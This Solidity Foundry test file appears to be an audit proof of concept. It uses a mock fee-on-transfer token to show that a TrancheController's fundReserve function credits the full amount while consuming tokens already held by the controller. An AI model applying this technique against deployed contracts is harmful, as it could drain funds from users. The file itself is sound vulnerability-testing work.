// SPDX-License-Identifier: AGPL-3.0
pragma solidity ^0.8.18;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";

import {Authorizer} from "../../../src/periphery/Authorizer.sol";
import {TrancheController} from "../../../src/TrancheController.sol";

contract RecipientFeeToken is ERC20 {
    uint256 internal constant MAX_BPS = 10_000;

    address public taxedRecipient;
    uint256 public feeBps;
    uint256 public totalFees;

    constructor() ERC20("Recipient Fee Asset", "rFEE") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }

    function setTax(address recipient, uint256 bps) external {
        taxedRecipient = recipient;
        feeBps = bps;
    }

    function _transfer(address from, address to, uint256 amount) internal override {
        if (to == taxedRecipient && feeBps != 0) {
            uint256 fee = (amount * feeBps) / MAX_BPS;
            uint256 received = amount - fee;
            totalFees += fee;
            super._transfer(from, address(0xdead), fee);
            super._transfer(from, to, received);
            return;
        }

        super._transfer(from, to, amount);
    }
}

contract SimpleAssetVault is ERC20 {
    using SafeERC20 for ERC20;

    ERC20 public immutable underlying;

    constructor(ERC20 asset_) ERC20("Simple Asset Vault", "sv") {
        underlying = asset_;
    }

    function asset() external view returns (address) {
        return address(underlying);
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        underlying.safeTransferFrom(msg.sender, address(this), assets);
        _mint(receiver, assets);
        return assets;
    }

    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets) {
        if (msg.sender != owner) {
            _spendAllowance(owner, msg.sender, shares);
        }
        _burn(owner, shares);
        underlying.safeTransfer(receiver, shares);
        return shares;
    }

    function maxRedeem(address owner) external view returns (uint256) {
        return balanceOf(owner);
    }

    function previewWithdraw(uint256 assets) external pure returns (uint256) {
        return assets;
    }

    function convertToAssets(uint256 shares) external pure returns (uint256) {
        return shares;
    }

    function totalAssets() external view returns (uint256) {
        return underlying.balanceOf(address(this));
    }
}

contract HS_TOS_003_Test is Test {
    address internal governance = address(0xA11CE);
    address internal management = address(0xB0B);
    address internal funder = address(0xCAFE);

    RecipientFeeToken internal asset;
    SimpleAssetVault internal mainVault;
    SimpleAssetVault internal reserveVault;
    Authorizer internal authorizer;
    TrancheController internal controller;

    function setUp() public {
        asset = new RecipientFeeToken();
        mainVault = new SimpleAssetVault(asset);
        reserveVault = new SimpleAssetVault(asset);
        authorizer = new Authorizer(governance, management);
        controller = new TrancheController(address(asset), address(mainVault), address(authorizer));

        vm.prank(governance);
        controller.setReserveVault(address(reserveVault));

        asset.setTax(address(controller), 1_000);
    }

    function test_exploit_HS_TOS_003_fee_token_funding_consumes_controller_loose_assets() public {
        uint256 amount = 100e18;
        uint256 fee = 10e18;

        asset.mint(funder, amount);
        asset.mint(address(controller), fee);

        uint256 controllerLooseBefore = asset.balanceOf(address(controller));
        uint256 reserveBefore = controller.reserveAssets();

        vm.startPrank(funder);
        asset.approve(address(controller), amount);
        controller.fundReserve(amount);
        vm.stopPrank();

        assertEq(controllerLooseBefore, fee, "witness precondition: controller has loose assets");
        assertEq(asset.totalFees(), fee, "fee was taken when funding pulled assets");
        assertEq(asset.balanceOf(address(controller)), 0, "exact deposit consumed controller loose assets");
        assertEq(controller.reserveAssets() - reserveBefore, amount, "reserve credited the caller supplied amount");
        assertEq(asset.balanceOf(address(reserveVault)), amount, "reserve received full amount via loose top-up");
    }

    function test_exploit_HS_TOS_003_fee_token_funding_reverts_without_loose_assets() public {
        uint256 amount = 100e18;

        asset.mint(funder, amount);

        vm.startPrank(funder);
        asset.approve(address(controller), amount);
        vm.expectRevert();
        controller.fundReserve(amount);
        vm.stopPrank();
    }
}
